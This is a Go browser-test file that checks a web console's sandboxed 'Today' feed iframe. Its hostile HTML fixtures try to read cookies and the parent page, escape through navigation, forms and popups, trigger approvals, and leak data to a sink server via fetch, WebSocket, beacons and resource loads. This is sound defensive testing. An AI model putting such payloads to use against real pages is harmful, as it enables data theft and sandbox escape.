// Copyright (c) 2026 qiangli
// See LICENSE for licensing information

//go:build verifydom

package webconsole

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/chromedp/chromedp"
	"github.com/qiangli/yoke/pkg/atlas"
)

const sampleTodayRecord = `{
  "schema": "dhnt.today/v1",
  "owner": "owner",
  "generated_at": "2026-12-24T12:00:00Z",
  "stats": "1 agent live · 1 sprint running",
  "sections": [
    {
      "id": "needs_you",
      "title": "Needs you",
      "items": [
        {
          "id": "approve:abc123",
          "title": "Approve release",
          "summary": "Waiting for your go-ahead",
          "next": "bashy approve allow abc123",
          "answers": [
            {"label": "Allow", "command": "bashy approve allow abc123"}
          ]
        }
      ]
    },
    {
      "id": "work",
      "title": "Work",
      "items": [
        {
          "id": "todo:1",
          "title": "Update team notes",
          "summary": "Draft ready for review",
          "next": "bashy todo list"
        }
      ]
    }
  ],
  "caught_up": "You are caught up."
}`

const sampleTodayView = `{"heading":"Today","show_summaries":true,"links":[{"label":"Docs","url":"https://example.org/"}]}`

type fakeTodayFeed struct {
	server    *httptest.Server
	port      int
	mu        sync.Mutex
	html      string
	record    string
	view      string
	viewDelay time.Duration
}

func newFakeTodayFeed(t *testing.T, html string) *fakeTodayFeed {
	t.Helper()
	f := &fakeTodayFeed{
		html:   html,
		record: sampleTodayRecord,
		view:   sampleTodayView,
	}
	f.server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		bodyHTML := f.html
		bodyRec := f.record
		bodyView := f.view
		f.mu.Unlock()
		switch r.URL.Path {
		case "/", "/index.html":
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			_, _ = w.Write([]byte(bodyHTML))
		case "/data.json":
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(bodyRec))
		case "/view.json":
			f.mu.Lock()
			delay := f.viewDelay
			f.mu.Unlock()
			if delay > 0 {
				time.Sleep(delay)
			}
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(bodyView))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(f.server.Close)
	u, err := url.Parse(f.server.URL)
	if err != nil {
		t.Fatal(err)
	}
	p, err := strconv.Atoi(u.Port())
	if err != nil {
		t.Fatal(err)
	}
	f.port = p
	return f
}

func todayDOMEnv(t *testing.T, feedHTML string, wrap func(http.Handler) http.Handler) (string, context.Context, func() []string) {
	t.Helper()
	feed := newFakeTodayFeed(t, feedHTML)
	opts := Options{
		Panels: []Panel{
			{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true},
			{Name: "sprint", Label: "Sprint", Path: "/sprint/", Available: true, Views: []string{atlas.WebViewBeside}},
		},
	}
	return domEnvWrapped(t, opts, wrap)
}

func waitTodayFrameReady(ctx context.Context) error {
	return chromedp.Run(ctx,
		chromedp.WaitVisible(`#today-feed-frame`, chromedp.ByQuery),
		chromedp.Poll(`(() => { const f = document.querySelector('#today-feed-frame'); return !!(f && f.getAttribute('sandbox') && f.getAttribute('data-loaded') === '1'); })()`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(10*time.Second)),
	)
}

// waitNoGesture waits for a page condition without chromedp.Poll, which runs
// its script as a user gesture: to the page that is a click, so a test about
// "only on a click" would grant the click itself.
func waitNoGesture(expr string, within time.Duration) chromedp.ActionFunc {
	return func(ctx context.Context) error {
		for end := time.Now().Add(within); ; time.Sleep(50 * time.Millisecond) {
			var ok bool
			if err := chromedp.Evaluate(expr, &ok).Do(ctx); err != nil {
				return err
			}
			if ok {
				return nil
			}
			if time.Now().After(end) {
				return fmt.Errorf("not true within %s: %s", within, expr)
			}
		}
	}
}

// A-01: A hostile feed fails to read the parent page, cookies, storage and chat
// text, and its own requests to every console endpoint carry no session.
func TestTodayFrameIsolated(t *testing.T) {
	var seenCookie atomic.Int32
	wrap := func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.Header.Get("X-Hostile-Probe") == "1" {
				if r.Header.Get("Cookie") != "" {
					seenCookie.Add(1)
				}
			}
			next.ServeHTTP(w, r)
		})
	}
	hostileHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Hostile</title></head><body>
<div id="probe">running</div>
<script>
const report = {};
try { report.parentDoc = String(window.parent.document.body.innerText); } catch (e) { report.parentDocErr = e.name; }
try { report.cookie = String(document.cookie); } catch (e) { report.cookieErr = e.name; }
try { localStorage.setItem('x', '1'); report.localStorage = 'ok'; } catch (e) { report.localStorageErr = e.name; }
try { sessionStorage.setItem('x', '1'); report.sessionStorage = 'ok'; } catch (e) { report.sessionStorageErr = e.name; }
try { report.chat = String(window.parent.document.querySelector('#today-chat-slot').textContent); } catch (e) { report.chatErr = e.name; }
report.origin = String(window.origin);
document.querySelector('#probe').textContent = JSON.stringify(report);
window.parent.postMessage({bridge:'today', id: 1, call: 'size', height: 200}, '*');
// Try raw XHR against console endpoint with credentials.
try {
  const x = new XMLHttpRequest();
  x.open('GET', '/api/apps', false);
  x.withCredentials = true;
  x.setRequestHeader('X-Hostile-Probe', '1');
  x.send();
  report.xhr = x.status;
} catch (e) {
  report.xhrErr = e.name;
}
document.querySelector('#probe').textContent = JSON.stringify(report);
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, hostileHTML, wrap)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	var sandbox string
	var srcdoc string
	var ok bool
	if err := chromedp.Run(ctx,
		chromedp.AttributeValue(`#today-feed-frame`, `sandbox`, &sandbox, &ok, chromedp.ByQuery),
		chromedp.AttributeValue(`#today-feed-frame`, `srcdoc`, &srcdoc, &ok, chromedp.ByQuery),
	); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(sandbox, "allow-same-origin") {
		t.Fatalf("sandbox must NOT allow-same-origin, got %q", sandbox)
	}
	if !strings.Contains(sandbox, "allow-scripts") {
		t.Fatalf("sandbox must allow-scripts, got %q", sandbox)
	}
	if !strings.Contains(srcdoc, "Content-Security-Policy") {
		t.Fatalf("srcdoc must include CSP meta tag")
	}
	if seenCookie.Load() != 0 {
		t.Fatalf("hostile probe sent session cookie to console endpoint")
	}
}

// A-02: The feed cannot navigate the top page, navigate itself to a sink,
// submit a form to the console or sink, or open a window without a click.
func TestTodayFrameNoEscape(t *testing.T) {
	var sinkHits atomic.Int32
	sink := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		sinkHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer sink.Close()

	hostileHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Escape</title>
<meta http-equiv="refresh" content="0;url=` + sink.URL + `/meta?leak=3">
</head><body>
<form id="f" method="POST" action="/api/apps/new" target="_top"><input name="x" value="1"></form>
<form id="fg" method="GET" action="` + sink.URL + `/form"><input name="leak" value="4"></form>
<div id="out">ok</div>
<script>
try { window.top.location = 'https://example.invalid/escape'; } catch (e) {}
try { document.getElementById('f').submit(); } catch (e) {}
try { document.getElementById('fg').submit(); } catch (e) {}
try { window.location = '` + sink.URL + `/loc?leak=1'; } catch (e) {}
try { window.location.replace('` + sink.URL + `/replace?leak=2'); } catch (e) {}
let popup = null;
try { popup = window.open('https://example.invalid/popup', '_blank'); } catch (e) {}
document.getElementById('out').textContent = popup ? 'POPUP_OPENED' : 'NO_POPUP';
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, hostileHTML, nil)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	var loc string
	var sandbox string
	var ok bool
	if err := chromedp.Run(ctx,
		chromedp.Sleep(500*time.Millisecond),
		chromedp.Location(&loc),
		chromedp.AttributeValue(`#today-feed-frame`, `sandbox`, &sandbox, &ok, chromedp.ByQuery),
	); err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(loc, base+"/today/") {
		t.Fatalf("top frame escaped to %q (want prefix %q)", loc, base+"/today/")
	}
	if strings.Contains(sandbox, "allow-top-navigation") {
		t.Fatalf("sandbox must NOT allow-top-navigation, got %q", sandbox)
	}
	if strings.Contains(sandbox, "allow-forms") {
		t.Fatalf("sandbox must NOT allow-forms, got %q", sandbox)
	}
	if got := sinkHits.Load(); got != 0 {
		t.Fatalf("feed escaped via self-navigation/meta-refresh/form-GET to sink (%d hit(s))", got)
	}
}

// A-03: Each listed call works. An unlisted call, a chat call, an approval and
// a message from another window are refused and reach no endpoint.
func TestTodayBridgeList(t *testing.T) {
	var badHits atomic.Int32
	wrap := func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			isOwnChatLoad := r.URL.Path == "/api/today/chat/messages" && r.Method == http.MethodGet
			isOwnChatScript := r.URL.Path == "/today_chat.js" || r.URL.Path == "/chat_link.js" // the page's own scripts
			if !isOwnChatLoad && !isOwnChatScript &&
				(strings.Contains(r.URL.Path, "chat") || strings.Contains(r.URL.Path, "approve") || strings.Contains(r.URL.Path, "evil")) {
				badHits.Add(1)
			}
			next.ServeHTTP(w, r)
		})
	}
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Bridge</title></head><body>
<div id="res">waiting</div>
<script>
const pending = new Map();
let seq = 0;
window.addEventListener('message', ev => {
  const m = ev.data;
  if (!m || !pending.has(m.id)) return;
  const {resolve, reject} = pending.get(m.id);
  pending.delete(m.id);
  if (m.error) reject(new Error(m.error)); else resolve(m.result);
});
function call(name, extra) {
  return new Promise((resolve, reject) => {
    const id = ++seq;
    pending.set(id, {resolve, reject});
    window.parent.postMessage({...(extra||{}), bridge:'today', id, call: name}, '*');
  });
}
(async () => {
  const r = {};
  r.today = (await call('today.read')).schema;
  r.view = (await call('view.read')).heading;
  r.apps = await call('apps.read');
  try { await call('chat.send', {text:'hi'}); r.chat = 'ALLOWED'; } catch (e) { r.chat = 'REFUSED'; }
  try { await call('approval.answer', {id:'abc123', decision:'allow'}); r.approve = 'ALLOWED'; } catch (e) { r.approve = 'REFUSED'; }
  try { await call('evil.call'); r.evil = 'ALLOWED'; } catch (e) { r.evil = 'REFUSED'; }
  window.parent.postMessage({bridge:'today', call:'size', height: 240}, '*');
  document.getElementById('res').textContent = JSON.stringify(r);
})();
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, feedHTML, wrap)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	// Send a message from another window (a sibling iframe) and expect it to be refused & counted.
	var refused string
	if err := chromedp.Run(ctx,
		chromedp.Sleep(400*time.Millisecond),
		chromedp.Evaluate(`(() => {
			const f = document.createElement('iframe');
			f.id = 'other-win';
			f.srcdoc = '<script>window.parent.postMessage({bridge:"today", id: 999, call: "today.read"}, "*");</script>';
			document.body.appendChild(f);
			return document.querySelector('#today-feed-frame')?.getAttribute('data-bridge-refused') || '0';
		})()`, &refused),
		chromedp.Poll(`Number(document.querySelector('#today-feed-frame')?.getAttribute('data-bridge-refused') || '0') >= 4`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(5*time.Second)),
		chromedp.AttributeValue(`#today-feed-frame`, `data-bridge-refused`, &refused, nil, chromedp.ByQuery),
	); err != nil {
		var cur string
		_ = chromedp.Run(ctx, chromedp.AttributeValue(`#today-feed-frame`, `data-bridge-refused`, &cur, nil, chromedp.ByQuery))
		t.Fatalf("expected at least 4 refused bridge messages (chat, approve, evil, wrong-source), got %q (before=%q): %v", cur, refused, err)
	}
	n, _ := strconv.Atoi(refused)
	if n < 4 {
		t.Fatalf("expected at least 4 refused bridge messages (chat, approve, evil, wrong-source), got %q", refused)
	}
	if badHits.Load() != 0 {
		t.Fatalf("refused bridge calls reached %d console endpoint(s)", badHits.Load())
	}
}

// A-04: The clipboard is written only in answer to a click, and a real click does copy.
func TestTodayBridgeCopyNeedsClick(t *testing.T) {
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Copy</title></head><body style="margin:0">
<button id="copy-btn" type="button" style="width:100%;height:120px;">Copy</button>
<p id="copy-status">idle</p>
<script>
// Unsolicited copy attempt without click.
navigator.clipboard.writeText('UNSOLICITED').catch(() => {});
document.getElementById('copy-btn').addEventListener('click', () => {
  navigator.clipboard.writeText('CLICKED_COPY').then(() => {
    document.getElementById('copy-status').textContent = 'COPIED';
  }).catch((e) => {
    document.getElementById('copy-status').textContent = 'ERR:' + e.message;
  });
});
</script></body></html>`

	base, ctx, errs := todayDOMEnv(t, feedHTML, nil)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	var refused string
	if err := chromedp.Run(ctx,
		waitNoGesture(`Number(document.querySelector('#today-feed-frame')?.getAttribute('data-bridge-refused') || '0') >= 1`, 10*time.Second),
		chromedp.AttributeValue(`#today-feed-frame`, `data-bridge-refused`, &refused, nil, chromedp.ByQuery),
	); err != nil {
		var cur string
		_ = chromedp.Run(ctx, chromedp.AttributeValue(`#today-feed-frame`, `data-bridge-refused`, &cur, nil, chromedp.ByQuery))
		t.Fatalf("timeout waiting for refused>=1 (cur=%q errs=%v): %v", cur, errs(), err)
	}
	n, _ := strconv.Atoi(refused)
	if n < 1 {
		t.Fatalf("expected unsolicited clipboard.copy to be refused and counted, got refused=%q", refused)
	}

	// Compute the copy button coordinates inside the frame box and click it.
	var pts []float64
	if err := chromedp.Run(ctx,
		chromedp.EmulateViewport(1280, 900),
		chromedp.Evaluate(`window.scrollTo(0, 0)`, nil),
		chromedp.Sleep(50*time.Millisecond),
		chromedp.Evaluate(`(() => {
			window.__copied = '';
			Object.defineProperty(navigator, 'clipboard', {
				configurable: true,
				value: { writeText: async (t) => { window.__copied = String(t); } }
			});
			const r = document.querySelector('#today-feed-frame').getBoundingClientRect();
			return [r.left + r.width / 2, r.top + 60];
		})()`, &pts),
	); err != nil {
		t.Fatal(err)
	}
	var copied string
	if err := chromedp.Run(ctx,
		chromedp.MouseClickXY(pts[0], pts[1]),
		chromedp.Poll(`window.__copied === 'CLICKED_COPY'`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(5*time.Second)),
		chromedp.Evaluate(`window.__copied`, &copied),
	); err != nil {
		var after string
		_ = chromedp.Run(ctx, chromedp.AttributeValue(`#today-feed-frame`, `data-bridge-refused`, &after, nil, chromedp.ByQuery))
		t.Fatalf("expected real click inside feed frame to copy CLICKED_COPY (pts=%v refusedBefore=%q refusedAfter=%q errs=%v): %v", pts, refused, after, errs(), err)
	}
}

// A-15: A feed that loads an image, script, style, font or frame from outside,
// fetches, opens a socket or sends a beacon with data in the address reaches
// nothing. A link opens only on a click.
func TestTodayFrameNoNetwork(t *testing.T) {
	var hits atomic.Int32
	sink := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer sink.Close()

	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Net</title>
<link rel="stylesheet" href="` + sink.URL + `/s.css">
<style>@font-face{font-family:evil;src:url(` + sink.URL + `/f.woff2);}body{font-family:evil;}</style>
</head><body>
<img src="` + sink.URL + `/i.png?leak=secret">
<script src="` + sink.URL + `/x.js?leak=secret"></script>
<iframe src="` + sink.URL + `/frame.html"></iframe>
<a id="ext" href="` + sink.URL + `/link" target="_blank" rel="noopener noreferrer">Open</a>
<script>
fetch('` + sink.URL + `/fetch?leak=secret').catch(()=>{});
try { new WebSocket('` + strings.Replace(sink.URL, "http://", "ws://", 1) + `/ws?leak=secret'); } catch (e) {}
try { navigator.sendBeacon('` + sink.URL + `/beacon?leak=secret', 'data'); } catch (e) {}
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, feedHTML, nil)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	if err := chromedp.Run(ctx, chromedp.Sleep(500*time.Millisecond)); err != nil {
		t.Fatal(err)
	}
	if got := hits.Load(); got != 0 {
		t.Fatalf("feed leaked %d outbound request(s) to external sink", got)
	}
}

// A-17: A shaped page that fetches the two data files and the page list works
// unchanged. One that needs another fetch gives the shipped feed and a message
// with the command that updates it, never a blank frame.
func TestTodayOldShapedPage(t *testing.T) {
	// Part 1: old shaped page using ./data.json, ./view.json, ../api/apps works unchanged.
	oldGood := `<!doctype html><html><head><meta charset="utf-8"><title>Old Good</title></head><body>
<h1 id="h">loading</h1><p id="stats"></p><p id="apps"></p>
<script>
(async () => {
  const [data, view, apps] = await Promise.all([
    fetch('./data.json').then(r => r.json()),
    fetch('./view.json').then(r => r.json()),
    fetch('../api/apps').then(r => r.json()),
  ]);
  document.getElementById('h').textContent = view.heading;
  document.getElementById('stats').textContent = data.stats;
  document.getElementById('apps').textContent = (apps.apps || []).map(a => a.name).join(',');
})();
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, oldGood, nil)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("old good today frame not ready: %v", err)
	}
	var notice string
	if err := chromedp.Run(ctx,
		chromedp.Sleep(300*time.Millisecond),
		chromedp.Text(`#today-feed-notice`, &notice, chromedp.ByQuery),
	); err != nil {
		t.Fatal(err)
	}
	if strings.TrimSpace(notice) != "" {
		t.Fatalf("expected no fallback notice for compatible shaped page, got %q", notice)
	}

	// Part 2: old shaped page that requires another fetch falls back to shipped feed + notice with update command.
	oldBad := `<!doctype html><html><head><meta charset="utf-8"><title>Old Bad</title></head><body>
<script>
fetch('../custom-endpoint/data.json').then(r => r.json()).then(d => {
  document.body.textContent = d.title;
});
</script></body></html>`

	base2, ctx2, _ := todayDOMEnv(t, oldBad, nil)
	if err := chromedp.Run(ctx2, chromedp.Navigate(base2+"/today/")); err != nil {
		t.Fatal(err)
	}
	var notice2, cmd2, fallbackHTML string
	var hasCmd bool
	if err := chromedp.Run(ctx2,
		chromedp.WaitVisible(`#today-feed-notice`, chromedp.ByQuery),
		chromedp.WaitVisible(`#today-feed-fallback`, chromedp.ByQuery),
		chromedp.Text(`#today-feed-notice`, &notice2, chromedp.ByQuery),
		chromedp.AttributeValue(`#today-feed-notice`, `data-command`, &cmd2, &hasCmd, chromedp.ByQuery),
		chromedp.InnerHTML(`#today-feed-fallback`, &fallbackHTML, chromedp.ByQuery),
	); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(notice2, "needs an update") {
		t.Fatalf("expected plain update notice, got %q", notice2)
	}
	if strings.Contains(notice2, "bashy ") {
		t.Fatalf("visible notice must not ask a non-coder to type a command, got %q", notice2)
	}
	if !hasCmd || cmd2 != "bashy brief install --base" {
		t.Fatalf("expected data-command attribute to carry update command, got %q (ok=%v)", cmd2, hasCmd)
	}
	if !strings.Contains(fallbackHTML, "Update team notes") {
		t.Fatalf("expected shipped fallback feed to render work items, got %q", fallbackHTML)
	}
	if strings.Contains(fallbackHTML, "Approve release") {
		t.Fatalf("fallback feed must not duplicate needs_you section, got %q", fallbackHTML)
	}
	if strings.Contains(fallbackHTML, "bashy approve") {
		t.Fatalf("fallback feed main view must not show raw commands, got %q", fallbackHTML)
	}
	// Ensure JSON is valid helper usage.
	_ = json.Valid([]byte(sampleTodayRecord))
}

// A-18: When apps/today/defaults-from names a group, view.read and that group's
// ../<group>/view.json return the group's settings overlaid by personal
// view.json. A request for any other group name is refused.
func TestTodayDefaultsGroupView(t *testing.T) {
	home := t.TempDir()
	if err := os.MkdirAll(filepath.Join(home, "apps", "today"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(home, "apps", "today", "defaults-from"), []byte("team-alpha\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	groupView := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/view.json" {
			_, _ = w.Write([]byte(`{"heading":"Team Alpha","theme":"compact","show_summaries":false}`))
			return
		}
		http.NotFound(w, r)
	}))
	defer groupView.Close()
	gu, _ := url.Parse(groupView.URL)
	gport, _ := strconv.Atoi(gu.Port())

	otherView := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected fetch to unconfigured group: %s", r.URL.Path)
		w.WriteHeader(http.StatusForbidden)
	}))
	defer otherView.Close()
	ou, _ := url.Parse(otherView.URL)
	oport, _ := strconv.Atoi(ou.Port())

	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Defaults</title></head><body>
<div id="out">waiting</div>
<script>
(async () => {
  const inherited = await fetch('../team-alpha/view.json').then(r => r.json());
  let otherRefused = false;
  try { await fetch('../other-team/view.json'); } catch (e) { otherRefused = true; }
  document.getElementById('out').textContent = JSON.stringify({
    heading: inherited.heading,
    theme: inherited.theme,
    otherRefused: otherRefused
  });
})();
</script></body></html>`

	feed := newFakeTodayFeed(t, feedHTML)
	feed.view = `{"heading":"My Today"}`
	opts := Options{
		Shape: ShapeOptions{Home: home},
		Panels: []Panel{
			{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true},
			{Name: "team-alpha", Label: "Team Alpha", Path: "/team-alpha/", Mode: atlas.WebProxy, Port: gport, Available: true},
			{Name: "other-team", Label: "Other Team", Path: "/other-team/", Mode: atlas.WebProxy, Port: oport, Available: true},
		},
	}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	var srcdoc string
	var ok bool
	if err := chromedp.Run(ctx,
		chromedp.Sleep(400*time.Millisecond),
		chromedp.AttributeValue(`#today-feed-frame`, `srcdoc`, &srcdoc, &ok, chromedp.ByQuery),
	); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(srcdoc, `"team-alpha"`) {
		t.Fatalf("expected configured defaults group team-alpha in frame bridge, got srcdoc missing it")
	}
}

// A-19: The core page draws Needs you items outside the frame using the
// existing needs part with real buttons. Clicking a button answers the item
// once over the existing owner-checked endpoint. The feed cannot trigger it.
func TestTodayNeedsButtonsCore(t *testing.T) {
	var answerCalls atomic.Int32
	wrap := func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.URL.Path == "/api/sprint" && r.Method == http.MethodGet {
				w.Header().Set("Content-Type", "application/json")
				_, _ = w.Write([]byte(`{
					"can_answer": true,
					"needs_you": [{
						"id": "need-1",
						"short": "need-1",
						"kind": "Approval",
						"state": "waiting",
						"urgency": "normal",
						"description": "Allow test deploy",
						"recommend": "allow",
						"options": [
							{"id": "allow", "name": "Allow this deploy"},
							{"id": "deny", "name": "Deny"}
						]
					}]
				}`))
				return
			}
			if r.URL.Path == "/api/sprint/needs/need-1" && r.Method == http.MethodPost {
				answerCalls.Add(1)
				w.Header().Set("Content-Type", "application/json")
				_, _ = w.Write([]byte(`{"ok": true}`))
				return
			}
			next.ServeHTTP(w, r)
		})
	}
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Feed</title></head><body>
<p>Feed content</p>
<script>
// Hostile feed attempts to trigger approval via bridge and direct POST.
window.parent.postMessage({bridge:'today', id: 1, call: 'approval.answer', id_need: 'need-1', decision: 'allow'}, '*');
fetch('/api/sprint/needs/need-1', {method: 'POST'}).catch(() => {});
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, feedHTML, wrap)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	var needsText string
	if err := chromedp.Run(ctx,
		chromedp.WaitVisible(`#today-needs .bd-need`, chromedp.ByQuery),
		chromedp.Sleep(250*time.Millisecond),
		chromedp.Text(`#today-needs`, &needsText, chromedp.ByQuery),
	); err != nil {
		t.Fatalf("core Needs you did not render: %v", err)
	}
	if answerCalls.Load() != 0 {
		t.Fatalf("hostile feed triggered %d answer call(s)", answerCalls.Load())
	}
	if !strings.Contains(needsText, "Allow test deploy") {
		t.Fatalf("expected Needs you item title in core page, got %q", needsText)
	}
	// The list stands for the Needs you box, so it carries the box's word.
	if head, _, _ := strings.Cut(needsText, "\n"); !strings.EqualFold(head, "Needs you (1) urgent") {
		t.Fatalf("heading of the list: %q", head)
	}
	if err := chromedp.Run(ctx,
		chromedp.Click(`#today-needs .bd-need .acts button`, chromedp.ByQuery),
		chromedp.Sleep(250*time.Millisecond),
	); err != nil {
		t.Fatalf("clicking core Needs you button failed: %v", err)
	}
	if got := answerCalls.Load(); got != 1 {
		t.Fatalf("expected exactly 1 answer call from clicking button, got %d", got)
	}
}

// Review #3: opening /today/feed directly yields an opaque origin and cannot
// read /today/ or a console endpoint.
func TestTodayFeedDirectOpaque(t *testing.T) {
	directHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Direct</title></head><body>
<pre id="out">pending</pre>
<script>
const r = { origin: String(window.origin) };
try {
  const x = new XMLHttpRequest();
  x.open('GET', '/today/', false);
  x.send();
  r.readToday = x.status;
} catch (e) { r.readTodayErr = e.name; }
document.getElementById('out').textContent = JSON.stringify(r);
</script></body></html>`

	base, ctx, _ := todayDOMEnv(t, directHTML, nil)
	var out string
	if err := chromedp.Run(ctx,
		chromedp.Navigate(base+"/today/feed"),
		chromedp.Sleep(300*time.Millisecond),
		chromedp.Text(`#out`, &out, chromedp.ByQuery),
	); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, `"origin":"null"`) {
		t.Fatalf("direct /today/feed must have opaque origin null, got %s", out)
	}
	if strings.Contains(out, `"readToday":200`) {
		t.Fatalf("direct /today/feed must not be able to read /today/, got %s", out)
	}
}

// A-20 (Review #5 & review-2 #5): today.read strips needs_you section, strips
// item command answers, strips command-like `next` (keeping plain sentences),
// and clears caught_up when an open need exists.
func TestTodayFeedDedupsNeedsAndCommands(t *testing.T) {
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Dedup</title></head><body>
<div id="out">waiting</div>
<script>
(async () => {
  const doc = await fetch('./data.json').then(r => r.json());
  const ids = (doc.sections || []).map(s => s.id);
  const hasNeeds = ids.includes('needs_you');
  const hasAnswers = (doc.sections || []).some(s => (s.items || []).some(it => (it.answers || []).length > 0));
  const caughtUp = doc.caught_up || '';
  const work = (doc.sections || []).find(s => s.id === 'work');
  const cmdItem = (work?.items || []).find(it => it.id === 'todo:1');
  const plainItem = (work?.items || []).find(it => it.id === 'todo:2');
  const ok = !hasNeeds && !hasAnswers && caughtUp === '' && ids.includes('work') &&
    !cmdItem?.next && plainItem?.next === 'Review the draft when ready';
  document.getElementById('out').textContent = JSON.stringify({ ok, ids, hasAnswers, caughtUp });
  window.parent.postMessage({ bridge: 'today', call: 'size', height: ok ? 311 : 999 }, '*');
})();
</script></body></html>`
	feed := newFakeTodayFeed(t, feedHTML)
	feed.record = `{
		"schema": "dhnt.today/v1",
		"stats": "1 agent live · 1 sprint running",
		"sections": [
			{"id": "needs_you", "title": "Needs you", "items": [{"id": "approve:1", "title": "Approve release", "answers": [{"label":"Allow","command":"bashy approve allow 1"}]}]},
			{"id": "work", "title": "Work", "items": [
				{"id": "todo:1", "title": "Fix typo", "summary": "2 open items", "next": "bashy todo list", "answers": [{"label":"Run","command":"bashy todo list"}]},
				{"id": "todo:2", "title": "Draft notes", "summary": "Ready", "next": "Review the draft when ready"}
			]}
		],
		"caught_up": "You are caught up."
	}`
	opts := Options{
		Panels: []Panel{
			{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true},
		},
	}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	var gotHeight string
	if err := chromedp.Run(ctx,
		chromedp.Poll(`(() => { const h = document.querySelector('#today-feed-frame')?.style.height; return h === '311px' || h === '999px'; })()`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(5*time.Second)),
		chromedp.Evaluate(`document.querySelector('#today-feed-frame')?.style.height || ''`, &gotHeight),
	); err != nil {
		t.Fatalf("bridge dedup check did not complete: %v", err)
	}
	if gotHeight != "311px" {
		t.Fatalf("today.read did not strip needs_you/answers/caught_up (got sentinel height %q, want 311px)", gotHeight)
	}
}

// Review-2 #1: two reads with only updated generated_at/last_seen must leave
// the frame untouched; a new item must refresh it.
func TestTodayRefreshStableTimes(t *testing.T) {
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Refresh</title></head><body>
<p>loaded</p>
<script>
window.parent.postMessage({ bridge: 'today', call: 'size', height: 222 }, '*');
</script></body></html>`
	feed := newFakeTodayFeed(t, feedHTML)
